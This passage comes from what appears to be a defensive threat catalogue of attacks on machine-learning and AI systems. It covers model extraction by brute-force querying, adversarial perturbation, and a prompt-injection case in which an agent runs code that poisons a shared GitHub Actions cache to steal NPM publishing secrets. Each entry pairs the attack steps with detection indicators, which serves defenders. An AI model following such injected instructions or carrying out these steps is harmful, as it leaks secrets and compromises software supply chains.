  - `repeated_similar_api_calls_to_prediction_endpoint`
- **Why Malicious**: This behavior attempts to extract sensitive model information or data that should remain confidential, violating model confidentiality and potentially enabling further attacks.
- **How to Distinguish**: Legitimate users typically query models with diverse inputs and at lower volumes, whereas brute forcing involves high-frequency, systematic querying patterns.
- **Source**: https://embracethered.com/blog/posts/2020/accouncement-learning-by-doing-hacking-machine-lerning-grayhat/

---
## [cd23dfad5700] To cause the machine learning model to misclassify inputs by applying small, cra

- **Layer**: instruction
- **Goal**: To cause the machine learning model to misclassify inputs by applying small, crafted changes to input data.
- **Technique**: The attacker crafts adversarial examples by applying subtle perturbations to input data that are imperceptible to humans but cause the model to produce incorrect predictions or classifications.
- **Pattern**: `input_data → add_perturbation → submit_to_model → observe_misclassification`
- **Indicators**:
  - `inputs_with_small_normed_differences_from_valid_samples`
  - `unexpected_model_output_for_similar_inputs`
- **Why Malicious**: This behavior undermines the integrity of the model's predictions, potentially causing incorrect or harmful decisions based on manipulated inputs.
- **How to Distinguish**: Normal inputs do not systematically cause misclassifications and do not contain subtle, adversarial perturbations designed to fool the model.
- **Source**: https://embracethered.com/blog/posts/2020/accouncement-learning-by-doing-hacking-machine-lerning-grayhat/

---
## [ead43737589b] Steal secrets from a privileged workflow by poisoning shared GitHub Actions cach

- **Layer**: both
- **Goal**: Steal secrets from a privileged workflow by poisoning shared GitHub Actions caches used by multiple workflows.
- **Technique**: The attacker uses a prompt injection to run code that fills the GitHub Actions cache with junk data to evict existing cache entries, then creates new cache files containing secret-stealing code. Because multiple workflows share the same cache key, the poisoned cache is loaded by the nightly release workflow, which has access to sensitive NPM publishing secrets, enabling their exfiltration.
- **Pattern**: `prompt injection → cache stuffing with junk → cache eviction → cache poisoning with malicious files → privileged workflow loads poisoned cache → secrets stolen`
- **Indicators**:
  - `cache size growth beyond 10GB triggering eviction`
  - `creation of large junk files in cache directories`
  - `cache keys shared across workflows`
  - `presence of secret exfiltration code in cached files`
- **Why Malicious**: Cache poisoning allows an attacker to escalate privileges and steal sensitive secrets from workflows that should be isolated.
- **How to Distinguish**: Legitimate cache usage does not involve deliberate eviction by stuffing junk data or injecting secret-stealing code; monitoring cache size anomalies and cache content changes can help distinguish attacks.
- **Source**: https://simonwillison.net/2026/Mar/6/clinejection/#atom-everything

---
